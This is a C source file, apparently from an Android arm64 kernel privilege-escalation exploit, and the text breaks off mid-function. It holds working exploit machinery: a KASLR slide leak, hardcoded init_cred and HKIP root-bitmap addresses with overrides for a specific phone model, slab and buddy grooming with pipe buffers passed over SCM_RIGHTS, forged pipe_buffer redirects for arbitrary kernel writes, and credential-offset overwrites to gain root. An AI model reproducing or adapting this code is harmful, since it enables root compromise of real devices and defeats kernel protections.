#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/un.h>
#include <pthread.h>
#include <sched.h>
#include <dirent.h>
#include <signal.h>
#include <stdint.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/reboot.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/mount.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#define main ksnitch_main
#include "ksnitch.c"
#undef main

#include "glstage.h"

#if defined(GL_DEVICE_BUILD) && \
    (defined(GL_TEST_PRE_CARRIER_ABORT) || defined(GL_TEST_RT_PREEMPT))
#error "GL_TEST_* hooks are forbidden in device builds"
#endif

#if defined(GL_DEVICE_BUILD) && \
    (defined(GL_R9_TEST_RETRY) || defined(GL_R9_TEST_ABORT) || \
     defined(GL_R9_TEST_NONRETRY) || defined(GL_R9_TEST_SETPGIDFAIL))
#error "GL_R9_TEST_* hooks are forbidden in device builds"
#endif

#ifdef GL_R6_CAPTURE_PREP
#if !defined(GL_FIXED_GEOM) || (GL_FIXED_OBJS != 36) || \
    (GL_FIXED_OBJ_SIZE != 896)
#error "GL_R6_CAPTURE_PREP requires fixed 36x896 mm_struct slab geometry"
#endif
#if (GL_HDR != 0)
#error "GL_R6_CAPTURE_PREP requires GL_HDR=0 (compact template at S+0)"
#endif
#if !defined(GL_FORCE_UNIX_SPRAY) || !defined(GL_CHAIN_CRED) || \
    !defined(GL_CHAIN_PROBE) || !defined(GL_CAPTURE_OWNER) || \
    !defined(GL_SCHED_CAPTURE) || !defined(GL_NO_KALLSYMS) || \
    !defined(GL_HKIP_PID_ZERO_COLLAT)
#error "GL_R6_CAPTURE_PREP requires device-shaped chain macros"
#endif
#endif

/* offset of   str x1, [x2] ; ret   from _text, found by scanning .text of this
 * build.  unlocked_ioctl() is called with x1 = zero-extended cmd and x2 = arg,
 * so ioctl(fd, word, addr) becomes *(u64 *)addr = word. */
#define GADGET_STORE_OFF 0xdcecu

/* Link-time addresses of the kernel the zero-symbol chain targets.  The capture
 * leaks &rt_sched_class, so slide = leaked - GL_LINK_RT_SCHED_CLASS and every
 * other address the chain needs is link-time + slide -- no kallsyms, no
 * /syms.txt, nothing readable in the guest.
 *
 * The defaults below are the QEMU rehearsal kernel (build/kout-arm64/System.map,
 * the same Image run-exploit.sh boots).  The device build must override all of
 * them with the HMA-AL00 link-time values from work/ota/Image-hma.kallsyms. */
#ifndef GL_LINK_RT_SCHED_CLASS
#define GL_LINK_RT_SCHED_CLASS 0xffffff80095cdca0ull
#endif
#ifndef GL_LINK_RANDOM_TABLE
#define GL_LINK_RANDOM_TABLE 0xffffff800a66e670ull
#endif
#ifndef GL_LINK_INIT_CRED
#define GL_LINK_INIT_CRED 0xffffff800a4030c0ull
#endif
#ifndef GL_LINK_EMPTY_ZERO_PAGE
#define GL_LINK_EMPTY_ZERO_PAGE 0xffffff800a804000ull
#endif
#ifndef GL_LINK_HKIP_UID_ROOT_BITS
#define GL_LINK_HKIP_UID_ROOT_BITS 0xffffff800aa0c000ull
#endif
#ifndef GL_LINK_HKIP_GID_ROOT_BITS
#define GL_LINK_HKIP_GID_ROOT_BITS 0xffffff800aa0b000ull
#endif

/* Payload offset of FT->sched_class (+0x150) for a page whose payload
 * starts at S+GL_HDR: FT = S+0x1400, so the field the walk writes is at
 * kernel S+0x1550 = payload 0x1550-GL_HDR (0x1530 for xattr, 0x1550 for
 * an AF_UNIX datagram, whose payload starts at the page base). */
#define CAP_SCLASS_PAYLOAD_OFF (0x1550 - GL_HDR)

/* Captured KASLR slide; 0 until the fake-task capture has seen the write. */
static uint64_t g_cap_slide;

/* task_struct offset the one-write HKIP experiment needs: on this kernel
 * hkip_check_uid_root() reads the task's pid from task+0x5F8 on the device and
 * task+0x6F0 in the offline/QEMU layout.  A build that wants the one-write
 * variant must set the right one; the QEMU A/B target passes nothing (0x6F0). */
#ifndef GL_TASK_PID_OFF
#define GL_TASK_PID_OFF 0x6F0ull
#endif

/* task_struct offsets the credential chain uses.  Defaults are this QEMU
 * rehearsal kernel (offline DWARF).  The device build overrides them with
 * real_cred 0x7A8 / cred 0x7B0 / mm->owner 0x328 (notes/EVIDENCE.md 九·二十四补)
 * and GL_TASK_PID_OFF 0x5F8 -- no code change, just -D flags. */
#ifndef GL_OFF_REAL_CRED
#define GL_OFF_REAL_CRED 0x8A0u
#endif
#ifndef GL_OFF_CRED
#define GL_OFF_CRED 0x8A8u
#endif
#ifndef GL_OFF_MM_OWNER
#define GL_OFF_MM_OWNER 0x318u
#endif
/* mm->total_vm: 0xB8 in the QEMU/offline layout, 0xC8 on the device (task_vsize
 * reads ldr x8,[x0,#200] => total_vm at mm+0xC8; 0xB8 there is hiwater_rss).
 * The "/proc/<pid>/stat" vsize field is total_vm<<12 either way, so only the
 * write target must move. */
#ifndef GL_OFF_MM_TOTAL_VM
#define GL_OFF_MM_TOTAL_VM 0xB8u
#endif
/* task_struct field hkip_check_uid_root() reads as the bitmap index (pid):
 * 0x5F8 on the device.  Writing 0 there makes the check return 0 (allow). */
#ifndef GL_TASK_HKIP_INDEX_OFF
#define GL_TASK_HKIP_INDEX_OFF 0x5F8u
#endif
/* sysctl_bootid: the real .data target of random_table[5]; the device cleanup
 * writes it back after the chain (G5). */
#ifndef GL_LINK_SYSCTL_BOOTID
#define GL_LINK_SYSCTL_BOOTID 0ull
#endif

/* 39-bit VA layout (CONFIG_ARM64_VA_BITS_39): virt_to_page() macros. */
#ifndef GL_PAGE_OFFSET
#define GL_PAGE_OFFSET 0xffffffc000000000ULL
#endif
#ifndef GL_VMEMMAP
#define GL_VMEMMAP 0xffffffbf00000000ULL
#endif

/* ---- two-groom S2 integration -----------------------------------------
 * The S2 groom runs in a CHILD process so the S1 page already captured in this
 * one is never disturbed:
 *   - parent (S1 held, slide known) creates a SOCK_DGRAM socketpair and forks;
 *   - child execs this same binary with --s2: its groom returns the target
 *     order-3 block, two 1 MiB pipes take that block as kmalloc-16k bufs and
 *     the child passes S2 plus the four pipe fds back over SCM_RIGHTS, then
 *     parks for ever (the pipes must never be closed: their buffer pages point
 *     into the kernel);
 *   - parent redirects each pipe's buf[0].page to PG(S2)/PG(S2+0x4000) with the
 *     S1 fake locks, reads both pipes back and derives which object holds the
 *     bufs array.  Reading also empties the pipe, so the byte-write backend
 *     starts with nrbufs == 0 like its standalone verification did.
 */
static struct gl_page g_gl_page;
/* A3 (review2): one fake (lock, waiter) pair may be consumed by ONE write only.
 * The first walk dequeues the waiter and leaves its rb_node dirty; a second walk
 * on the same pair can spin for ever in rb_insert_color_cached (soft lockup, no
 * oops).  Every call site goes through s1_pair().
 *
 * BOUNDARY (review2 R5-3): this guard is a *diagnostic*, not a true fail-closed
 * one -- it prints PAIR-REUSE and returns 0, but the caller still calls
 * gl_write() with fake_lock=0 and the kernel may still run the walk on the
 * dirty pair (fake_lock=0 makes the walk read a NULL rt_mutex -> likely panic /
 * BUG).  The normal flow never reuses a pair (the numbering is fixed per
 * build), so this only fires on a coding error; do not treat it as a safe
 * abort.  A real fail-closed version would have to park before gl_write().
 * Pair numbering (GL_PAIR_COUNT = 11, occupancy 0x400..0xEE0 < donor 0x1000):
 *   0 write1 | 1,2 hkip bitmap (QEMU only) | 3 write2 | 4 write3
 *   5 bytezero | 6 S2-intact probe | 7,8 S2 redirects | 9 cleanup | 10 chain probe */
#define GL_PAIR_WRITE1   0
#define GL_PAIR_HKIP_UID 1
#define GL_PAIR_HKIP_GID 2
#define GL_PAIR_WRITE2   3
#define GL_PAIR_WRITE3   4
#define GL_PAIR_BYTEZERO 5
#define GL_PAIR_S2_PROBE 6
#define GL_PAIR_REDIRECT0 7
#define GL_PAIR_REDIRECT1 8
#define GL_PAIR_CLEANUP  9
#define GL_PAIR_PROBE    10
/* The boot_id oracle redirect used by the HKIP proof.  Index 6 is also the
 * S2-intact probe, but that only exists in GL_S2_VERIFY_ONLY builds, which park
 * long before the chain, so the two can never both run. */
#define GL_PAIR_ORACLE   GL_PAIR_S2_PROBE
static unsigned char g_pair_used[GL_PAIR_COUNT];
static int g_pair_reuse;
static uint64_t s1_pair(int idx)
{
	if (idx < 0 || idx >= GL_PAIR_COUNT) {
		printf("[gl] PAIR-REUSE: fake pair index %d out of range "
		       "(FAIL-CLOSED: no further walk)\n", idx);
		fflush(stdout);
		g_pair_reuse = 1;
		gl_note_pair_reuse();
		return 0;
	}
	if (g_pair_used[idx]) {
		printf("[gl] PAIR-REUSE: fake pair %d already consumed by an earlier "
		       "walk -> FAIL-CLOSED: no further walk will be allowed\n",
		       idx);
		fflush(stdout);
		g_pair_reuse = 1;
		gl_note_pair_reuse();
		return 0;
	}
	g_pair_used[idx] = 1;
	return g_gl_page.locks[idx];
}
static long g_last_mm_slabs = -1;
static long g_last_mm_total = -1;
static long g_last_mm_objects = -1;
static long g_mm_slabs_pre_spray = -1;
static long g_mm_total_pre_spray = -1;
static long g_mm_objects_pre_spray = -1;
static int g_reclaim_ok = 1;
static long buddy_order3(void);
static long buddy_free_order(int order);
static long cache_slabs(const char *name);
static char *g_argv1, *g_argv2;
#define GL_S2_PIPES 64
static int g_s2_rd[GL_S2_PIPES], g_s2_wr[GL_S2_PIPES];
static int g_s2_pipe_fd[GL_S2_PIPES][2];
static int g_s2_npipes;
static uint64_t g_s2_cand[2];
static uint64_t g_s2_bufs;
static int g_s2_sel = -1, g_s2_ready, g_s2_mode;
static int g_carrier_only_mode;   /* --carrier-only: zero-write carrier pre-flight */
static int g_s2_sock = -1;          /* parent end of the hand-off socketpair */
static int g_s2_resized = -1;       /* pipes whose F_SETPIPE_SZ(1 MiB) succeeded */
static int g_s2_nfd_pipes;          /* pipe pairs the parent received over SCM_RIGHTS */
static int g_s2_n_order4;           /* pipes the child resized to 4 MiB (order-4) */
static int g_s2_n_order3;           /* pipes the child resized to 2 MiB (order-3) */
static int g_s2_n_order2;           /* pipes the child resized to 1 MiB (order-2) */
static int g_s2_bufs_per_pipe = 1024; /* pipe_buffer[] entries of the hit pipe */

struct s2_pkt {
	uint64_t s2;
	int32_t resized;      /* pipes the child resized successfully */
	int32_t npipes;       /* pipes prewarmed before the release window */
	int32_t n_order4;     /* first n_order4 pipes were resized to 4 MiB (order-4) */
	int32_t n_order3;     /* remaining pipes resized to 2 MiB (order-3) */
	int32_t n_order2;     /* fallback pipes resized to 1 MiB (order-2) */
};
static int g_s2_go[2] = { -1, -1 }; /* parent writes 1 byte to start the child */

static uint64_t page_struct_for(uint64_t page_va)
{
    /* virt_to_page() on this kernel is
     *     ((struct page *)(__virt_to_pgoff(vaddr) | VMEMMAP_START))
     *     __virt_to_pgoff(kaddr) = ((kaddr & ~PAGE_OFFSET) / PAGE_SIZE * 64)
     * with COMPILE-TIME PAGE_OFFSET / VMEMMAP_START (arch/arm64/include/asm/
     * memory.h).  arm64 KASLR shifts the linear map through memstart_addr
     * instead of moving PAGE_OFFSET, so `kaddr & ~PAGE_OFFSET` still yields
     * (phys - memstart_addr) and the OR form stays valid across boots -- the
     * formula is the same one the kernel itself applies to the same address.
     * Guard: the address must be in the linear map and the page index must fit
     * the 4 GiB vmemmap window. */
    if (page_va < GL_PAGE_OFFSET)
        return 0;
    uint64_t off = page_va & ~GL_PAGE_OFFSET;
    if (off & 0xfff)
        return 0;
    if ((off >> 6) >= (1ULL << 32))
        return 0;
    return GL_VMEMMAP | (off >> 6);
}

/* Child side of the S2 hand-off: send the block address plus the four pipe
 * fds to the parent over the inherited socketpair. */
static int s2_child_send_pkt(const struct s2_pkt *pkt)
{
	const char *fdstr = getenv("GL_S2_FD");
	int sv = fdstr ? atoi(fdstr) : -1;
	struct msghdr mh;
	struct iovec iov;
	char cbuf[CMSG_SPACE(2 * GL_S2_PIPES * sizeof(int))];
	int fds[2 * GL_S2_PIPES];
	int nf = 0;

	if (sv < 0 || g_s2_npipes <= 0)
		return -1;
	for (int i = 0; i < g_s2_npipes; i++) {
		fds[nf++] = g_s2_pipe_fd[i][0];
		fds[nf++] = g_s2_pipe_fd[i][1];
	}
	memset(&mh, 0, sizeof mh);
	memset(cbuf, 0, sizeof cbuf);
	iov.iov_base = (void *)pkt;
	iov.iov_len = sizeof *pkt;
	mh.msg_iov = &iov;
	mh.msg_iovlen = 1;
	mh.msg_control = cbuf;
	mh.msg_controllen = sizeof cbuf;
	struct cmsghdr *cm = CMSG_FIRSTHDR(&mh);
	cm->cmsg_level = SOL_SOCKET;
	cm->cmsg_type = SCM_RIGHTS;
	cm->cmsg_len = CMSG_LEN((size_t)nf * sizeof(int));
	memcpy(CMSG_DATA(cm), fds, (size_t)nf * sizeof(int));
	return sendmsg(sv, &mh, 0) == (ssize_t)sizeof *pkt ? 0 : -1;
}

/* C1 (review): the pipes (and their 640-byte kcalloc(16,40) ring arrays from
 * kmalloc-1k) must be created BEFORE the groom releases the target order-3
 * block.  Otherwise the 640-byte allocation splits the freshly freed 32 KiB
 * page into a kmalloc-1k slab and the later F_SETPIPE_SZ's 10 KiB allocation
 * can never land there.  Called from the --s2 child before its groom starts;
 * after the release only F_SETPIPE_SZ runs.
 *
 * CRITICAL (2026-12-14, verified in build/Code_Opensource/kernel): there is NO
 * kmalloc-16k cache in this kernel, so S2 is a buddy allocation, not a slab.
 *   include/linux/slab.h:240-247  CONFIG_SLUB => KMALLOC_SHIFT_HIGH =
 *       PAGE_SHIFT + 1 = 13 => KMALLOC_MAX_CACHE_SIZE = 8192.
 *   mm/slab_common.c:1106        create_kmalloc_caches() only builds
 *       KMALLOC_SHIFT_LOW(3)..KMALLOC_SHIFT_HIGH(13), so the largest kmalloc
 *       cache is kmalloc-8k; kmalloc-16k/-32k/-64k are never registered.
 *   fs/pipe.c:1116               F_SETPIPE_SZ's bufs array is
 *       kcalloc(nr_pages, sizeof(struct pipe_buffer)) = 256 * 40 = 10240 B.
 *   mm/slub.c:__kmalloc           10240 > 8192 => kmalloc_large() => page
 *       allocator, get_order(10240) = 2 => one 16 KiB order-2 allocation.
 * So the discarded 32 KiB order-3 block is split by the buddy allocator into
 * two order-2 halves, S2 and S2+0x4000, and a 1 MiB pipe's bufs array can
 * occupy either half.  The original version gated the redirect on "how many
 * new kmalloc-16k slabs the resize created"; that cache does not exist, so the
 * gate read -1 on every run and S2 was fail-closed 12/12.  Placement is shown
 * by redirect + readback instead (s2_verify_and_arm()). */
static int s2_prewarm_pipes(void)
{
	unsigned char fill[4096];

	memset(fill, 0x53, sizeof fill);
	g_s2_npipes = 0;
	for (int i = 0; i < GL_S2_PIPES; i++) {
		int pfd[2];
		if (pipe(pfd) != 0) {
			printf("[s2] prewarm pipe %d failed errno=%d\n", i, errno);
			break;
		}
		if (write(pfd[1], fill, sizeof fill) != (ssize_t)sizeof fill) {
			printf("[s2] prewarm warm-write %d failed errno=%d\n", i,
			       errno);
			close(pfd[0]);
			close(pfd[1]);
			break;
		}
		g_s2_pipe_fd[g_s2_npipes][0] = pfd[0];
		g_s2_pipe_fd[g_s2_npipes][1] = pfd[1];
		g_s2_npipes++;
	}
	printf("[s2] prewarmed %d/%d pipes before the groom "
	       "(release window is the only order-2 allocation window)\n",
	       g_s2_npipes, GL_S2_PIPES);
	fflush(stdout);
	return g_s2_npipes > 0 ? 0 : -1;
}

/* Phase 1, called while this process is still root: fork the S2 groom child
 * now (so it will be root when it runs) but hold it on a pipe until the parent
 * has captured the slide.  Running the child groom concurrently with the S1
 * groom would fight over the same slabs, so it stays parked. */
static int s2_spawn(void)
{
	int sv[2];
	if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0)
		return -1;
	if (pipe(g_s2_go) != 0) {
		close(sv[0]); close(sv[1]);
		return -1;
	}
	pid_t pid = fork();
	if (pid == 0) {
		char fb[16];
		/* H10 (review): die with the parent instead of leaving 64 pipes
		 * behind, and do not inherit the parent's hundreds of spray fds. */
		prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
		close(sv[0]);
		close(g_s2_go[1]);
		char c;
		while (read(g_s2_go[0], &c, 1) < 0 && errno == EINTR)
			;
		{
			struct rlimit rl;
			unsigned long maxfd = 1024;
			if (getrlimit(RLIMIT_NOFILE, &rl) == 0 &&
			    rl.rlim_cur != RLIM_INFINITY && rl.rlim_cur > 1024)
				maxfd = (unsigned long)rl.rlim_cur;
			for (unsigned long fd = 3; fd < maxfd; fd++)
				if ((int)fd != sv[1])
					close((int)fd);
		}
		snprintf(fb, sizeof fb, "%d", sv[1]);
		setenv("GL_S2_MODE", "1", 1);
		setenv("GL_S2_FD", fb, 1);
		execl("/proc/self/exe", "exploit", g_argv1, g_argv2, "--s2",
		      (char *)NULL);
		_exit(127);
	}
	close(sv[1]);
	close(g_s2_go[0]);
	g_s2_go[0] = -1;
	g_s2_sock = sv[0];
	(void)pid;
	return 0;
}

/* Phase 2, called after the slide capture: release the child and receive the
 * S2 address plus the four pipe fds. */
static int s2_finish(uint64_t *s2_out)
{
	if (g_s2_sock < 0 || g_s2_go[1] < 0)
		return -1;
	{
		char go = 'G';
		if (write(g_s2_go[1], &go, 1) != 1)
			return -1;
		close(g_s2_go[1]);
		g_s2_go[1] = -1;
	}
	return 0;   /* recv happens in s2_acquire() */
}

static int s2_acquire(uint64_t *s2_out)
{
	struct msghdr mh;
	struct iovec iov;
	char cbuf[CMSG_SPACE(2 * GL_S2_PIPES * sizeof(int))];
	struct s2_pkt pkt;
	uint64_t s2 = 0;
	int got[2 * GL_S2_PIPES];
	int nfds = 0;
	int sv = g_s2_sock;

	for (int i = 0; i < 2 * GL_S2_PIPES; i++)
		got[i] = -1;

	if (sv < 0)
		return -1;
	memset(&mh, 0, sizeof mh);
	memset(cbuf, 0, sizeof cbuf);
	memset(&pkt, 0, sizeof pkt);
	iov.iov_base = &pkt;
	iov.iov_len = sizeof pkt;
	mh.msg_iov = &iov;
	mh.msg_iovlen = 1;
	mh.msg_control = cbuf;
	mh.msg_controllen = sizeof cbuf;
	/* the child grooms for several minutes */
	struct timeval tv = { 600, 0 };
	setsockopt(sv, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
	ssize_t n = recvmsg(sv, &mh, 0);
	close(sv);
	g_s2_sock = -1;
	if (n != (ssize_t)sizeof pkt)
		return -1;
	s2 = pkt.s2;
	for (struct cmsghdr *cm = CMSG_FIRSTHDR(&mh); cm;
	     cm = CMSG_NXTHDR(&mh, cm)) {
		if (cm->cmsg_level == SOL_SOCKET && cm->cmsg_type == SCM_RIGHTS) {
			int cnt = (int)((cm->cmsg_len - CMSG_LEN(0)) / sizeof(int));
			if (cnt > 2 * GL_S2_PIPES)
				cnt = 2 * GL_S2_PIPES;
			memcpy(got, CMSG_DATA(cm), (size_t)cnt * sizeof(int));
			nfds = cnt;
		}
	}
	if (nfds < 2)
		return -1;
	/* Reset first: the static tables are zero-initialised, and fd 0 is stdin,
	 * so an unfilled slot would be "read the console" in the verify pass. */
	for (int i = 0; i < GL_S2_PIPES; i++)
		g_s2_rd[i] = g_s2_wr[i] = -1;
	for (int i = 0; i < nfds / 2 && i < GL_S2_PIPES; i++) {
		g_s2_rd[i] = got[2 * i];
		g_s2_wr[i] = got[2 * i + 1];
	}
	g_s2_nfd_pipes = nfds / 2 < GL_S2_PIPES ? nfds / 2 : GL_S2_PIPES;
	g_s2_resized = pkt.resized;
	g_s2_n_order4 = pkt.n_order4;
	g_s2_n_order3 = pkt.n_order3;
	g_s2_n_order2 = pkt.n_order2;
	*s2_out = s2;
	return g_s2_nfd_pipes;
}

static int s2_verify_and_arm(int hwfd)
{
	uint64_t pg[2], w0[GL_S2_PIPES];
	int nrd[GL_S2_PIPES];
	int rc[2] = { -1, -1 };
	int hit[2] = { -1, -1 };
	int npipes, nread = 0;
	unsigned char b[8192];

	memset(w0, 0, sizeof w0);
	memset(nrd, 0, sizeof nrd);

	npipes = s2_finish(&g_s2_cand[0]);
	if (npipes < 0 || s2_acquire(&g_s2_cand[0]) < 0 || g_s2_cand[0] == 0) {
		printf("[s2] acquire failed (child did not deliver S2/fds)\n");
		return -1;
	}
	/* The freed order-3 block is S2 (32 KiB aligned).  `__free_one_page()`
	 * merges it with a free order-3 buddy immediately (measured: order4 +1,
	 * order3 -1 in s2v-r17), so the block that an order-4 request gets back is
	 * the 64 KiB aligned base S2 & ~0x8000.  Both halves are candidates: the
	 * order-4 case puts bufs[0].page at the 64 KiB base, and a boots without
	 * the merge puts it at one of the two 32 KiB halves. */
	{
		uint64_t base64 = g_s2_cand[0] & ~0x8000ULL;
		g_s2_cand[0] = base64;
		g_s2_cand[1] = base64 + 0x8000;
	}
	pg[0] = page_struct_for(g_s2_cand[0]);
	pg[1] = page_struct_for(g_s2_cand[1]);
	printf("[s2] acquired block=%#llx candidates=%#llx/%#llx pg=%#llx/%#llx "
	       "resized=%d delivered=%d order4=%d order3=%d order2=%d\n",
	       (unsigned long long)(g_s2_cand[0] & ~0x7fffULL),
	       (unsigned long long)g_s2_cand[0],
	       (unsigned long long)g_s2_cand[1],
	       (unsigned long long)pg[0], (unsigned long long)pg[1],
	       g_s2_resized, g_s2_nfd_pipes, g_s2_n_order4, g_s2_n_order3,
	       g_s2_n_order2);
	fflush(stdout);
	/* Fail closed only when the resize allocated NOTHING: with resized > 0 the
	 * child really did take a large bufs array after the release, so the
	 * candidates above are the places it can be.  Placement itself is proven
	 * below by redirect+readback -- never by a slab counter, because
	 * kmalloc-16k does not exist in this kernel (KMALLOC_SHIFT_HIGH =
	 * PAGE_SHIFT+1 = 13 => max cache 8 KiB; 20480/40960-byte pipe bufs arrays
	 * go to kmalloc_large()/orders 3/4). */
	if (g_s2_resized <= 0 || g_s2_nfd_pipes < 2) {
		printf("[s2] S2-GUARD-FAIL: child resized no pipe "
		       "(resized=%d delivered=%d) -> nothing holds the block\n",
		       g_s2_resized, g_s2_nfd_pipes);
		fflush(stdout);
		return -1;
	}
	if (!pg[0] || !pg[1]) {
		printf("[s2] S2-VERIFY-FAIL: candidate not in the linear map\n");
		fflush(stdout);
		return -1;
	}

	/* Redirect buf[0].page of BOTH candidates.  Each candidate is the *base*
	 * of a bufs array of one of the resized pipes, so the write lands in a
	 * bufs[0].page field (offset 0; pipe_set_size() resets curbuf to 0 and
	 * copies the head buffer to bufs[0], fs/pipe.c:1144).  Reading the pipe
	 * back then returns the page the field points at -- the bufs array itself,
	 * whose first 8 bytes are that same field.  word0 == PG(candidate) is
	 * therefore a self-proving witness that bufs == candidate; an untouched
	 * pipe reads its warm 0x53 fill instead.  Both candidate addresses lie in
	 * the same 64 KiB block, so the write that misses only touches bufs[]
	 * entries the pipe does not use (offset 0x8000 into a 40960-byte array). */
#ifndef GL_S2_ALLOW_BLIND_REDIRECT
	/* review2 P0-2: the redirect write is aimed at a kernel address we have NOT
	 * proven to hold a pipe bufs array.  On a miss it has already corrupted 8
	 * bytes of whatever lives there, which on the device is a panic source.
	 * Only builds that can be verified on QEMU (root: 4 MiB pipe -> order-4
	 * bufs from the merged block, measured S2-VERIFY-OK) define this; the device
	 * targets do not, so they fail closed without writing anything. */
	printf("[s2] S2-UNAVAILABLE: blind redirect writes are compiled out in this "
	       "build (GL_S2_ALLOW_BLIND_REDIRECT not defined) -> fail closed\n");
	fflush(stdout);
	(void)rc;
	return -1;
#endif
	for (int k = 0; k < 2; k++) {
		uint64_t pk = s1_pair(GL_PAIR_REDIRECT0 + k);
		if (!pk) {
			rc[k] = -1;
			printf("[s2] redirect cand%d: no fake pair (fail-closed)\n",
			       k);
			fflush(stdout);
			break;
		}
		rc[k] = gl_write(pk, g_gl_page.task,
				 g_s2_cand[k], pg[k], hwfd, 1);
		printf("[s2] redirect cand%d %#llx buf[0].page <- pg=%#llx rc=%d\n",
		       k, (unsigned long long)g_s2_cand[k],
		       (unsigned long long)pg[k], rc[k]);
		fflush(stdout);
	}

	/* Read 4095 of each 4096-byte buffer, so no buffer is released
	 * (anon_pipe_buf_release() must never put_page() a forged page).  One byte
	 * stays queued, which gl_bytezero_seed(1) accounts for. */
	for (int i = 0; i < g_s2_nfd_pipes; i++) {
		if (g_s2_rd[i] < 0)
			continue;
		ssize_t rn = read(g_s2_rd[i], b, 4095);
		if (rn <= 0)
			continue;
		nrd[i] = (int)rn;
		nread++;
		if (rn < 8)
			continue;
		memcpy(&w0[i], b, 8);
		for (int k = 0; k < 2; k++) {
			if (rc[k] == 0 && w0[i] == pg[k] && hit[k] < 0) {
				hit[k] = i;
				printf("[s2] HIT cand%d: pipe%d word0=%#llx == "
				       "PG(%#llx)\n", k, i,
				       (unsigned long long)w0[i],
				       (unsigned long long)g_s2_cand[k]);
				fflush(stdout);
			}
		}
	}
	printf("[s2] readback: read=%d/%d hits=cand0:pipe%d cand1:pipe%d\n",
	       nread, g_s2_nfd_pipes, hit[0], hit[1]);
	fflush(stdout);
	if (hit[0] < 0 && hit[1] < 0) {
		printf("[s2] VERDICT: S2-VERIFY-FAIL (no pipe bufs at either "
		       "candidate; byte-write backend stays disarmed)\n");
		for (int i = 0; i < g_s2_nfd_pipes; i++)
			if (nrd[i] > 0)
				printf("[s2]   pipe%d n=%d word0=%#llx\n", i,
				       nrd[i], (unsigned long long)w0[i]);
		fflush(stdout);
		return -1;
	}
	{
		int k = hit[0] >= 0 ? 0 : 1;
		g_s2_sel = hit[k];
		g_s2_bufs = g_s2_cand[k];
		/* pipe_buffer[] entries of the pipe that actually holds the base */
		g_s2_bufs_per_pipe = (g_s2_sel < 8) ? 1024 : 512;
		printf("[s2] VERDICT: S2-VERIFY-OK candidate%d bufs=%#llx pipe=%d "
		       "word0=PG(%#llx)\n",
		       k, (unsigned long long)g_s2_bufs, g_s2_sel,
		       (unsigned long long)g_s2_bufs);
		fflush(stdout);
	}

	{
		uint64_t lock = s1_pair(GL_PAIR_BYTEZERO);
		if (!lock) {
			printf("[s2] pair allocation failed (bytezero) -> "
			       "fail closed\n");
			fflush(stdout);
			return -1;
		}
		/* Exactly one gl_bytezero() call is planned (the HKIP pid=0 field),
		 * so the backend gets one fake lock/waiter pair. */
		int brc = gl_bytezero_init(g_s2_bufs, g_s2_wr[g_s2_sel],
					   (unsigned)g_s2_bufs_per_pipe, hwfd,
					   &lock, 1, g_gl_page.task);
		gl_bytezero_seed(1);   /* the read left one buffer (1 byte) queued */
		printf("[s2] bytezero arm rc=%d remaining=%d\n", brc,
		       gl_bytezero_remaining());
		fflush(stdout);
		if (brc == 0) {
			g_s2_ready = 1;
			return 0;
		}
	}
	return -1;
}

/* ---- S2 prototype: reclaim the just-discarded order-3 block with pipe
 * buffers instead of the AF_UNIX/xattr payload spray.
 *
 * The block that the groom just returned to the buddy allocator is the one
 * whose address we know (the leaker's mm sits in it).  Two 1 MiB pipes each
 * make F_SETPIPE_SZ allocate kcalloc(256, 40) = 10240 bytes, which comes from
 * the kmalloc-16k cache: one order-3 slab (32 KiB) holding two 16 KiB objects,
 * i.e. the two candidates S2+0 and S2+0x4000.  The pipes must never be closed:
 * their buffer pages point into the kernel.
 *
 * In this mode the process parks instead of continuing to the write phase, so
 * the placement can be probed by a parent (prototype) before the full chain is
 * wired.
 */
static void s2_reclaim_and_park(uint64_t s2)
{
	long r[GL_S2_PIPES];
	int resized = 0, bufs_per_pipe = 0, buf_order = 0;
	int n_order4 = 0, n_order3 = 0, n_order2 = 0;
	struct s2_pkt pkt;

	for (int i = 0; i < GL_S2_PIPES; i++)
		r[i] = -1;

	/* The slab is discarded when the last object is freed, and the tasks we
	 * just killed finish exiting asynchronously.  If the resize runs before
	 * that free the page is not in buddy yet; the normal spray survives this
	 * because it is thousands of allocations spread over time, so wait
	 * cheaply (a /sys read allocates almost nothing) until the mm_struct
	 * cache really lost the slab. */
	{
		long pre = g_last_mm_slabs, cur = pre;
		int waited = 0;
		for (int i = 0; i < 2000 && pre > 0; i++) {
			cur = cache_slabs("mm_struct");
			if (cur > 0 && cur < pre)
				break;
			usleep(200);
			waited++;
		}
		printf("[s2] waited %d x 200us for discard (pre=%ld cur=%ld)\n",
		       waited, pre, cur);
		fflush(stdout);
	}
	/* C1: the pipes exist already; only the ring resize happens now, and it
	 * is the only large allocation after the release.
	 *
	 * WHICH ORDER.  The freed block is one order-3 (32 KiB) slab page, but
	 * `__free_one_page()` merges it with a free order-3 buddy as soon as it is
	 * returned to the buddy allocator, and the measurement says that is
	 * exactly what happens: s2v-r17 printed
	 *     buddy before: order2=191 order3=161 order4=88
	 *     buddy after (64 x 2 MiB resizes): order2=191 order3=96 order4=89
	 * -> order3 -65 = -1 (the buddy removed by the merge) -64 (our requests),
	 *    order4 +1 = the merged block.  So the block does NOT sit in the
	 *    order-3 list: it sits in the ORDER-4 list, at its head (list_add).
	 * Therefore the matching request is order-4:
	 *     4 MiB pipe -> bufs = kcalloc(1024, 40) = 40960 B  (> 8192 so
	 *     kmalloc_large()) -> get_order(40960) = 4 -> the 64 KiB block whose
	 *     base is S2 rounded down to 64 KiB.  pipe->bufs == that base.
	 * A 2 MiB pipe (20480 B -> order-3) is kept as the second try for the
	 *   boots where no merge happened (then our block is an order-3 list
	 *   entry); 64 of those measured a clean miss in s2v-r16/s2v-r17.
	 * A 1 MiB pipe (10240 B -> order-2) is the third try / device fallback:
	 *   pipe-max-size is 1 MiB and exceeding it needs CAP_SYS_RESOURCE, so on
	 *   the device (uid 2000) only this one is reachable.
	 * No slab counter can prove anything here: there is no kmalloc-16k cache
	 * (KMALLOC_SHIFT_HIGH = 13); the parent proves placement by redirecting
	 * buf[0].page and reading the page back. */
#define S2_PIPES_ORDER4 8
#define S2_PIPES_ORDER3 40
	{
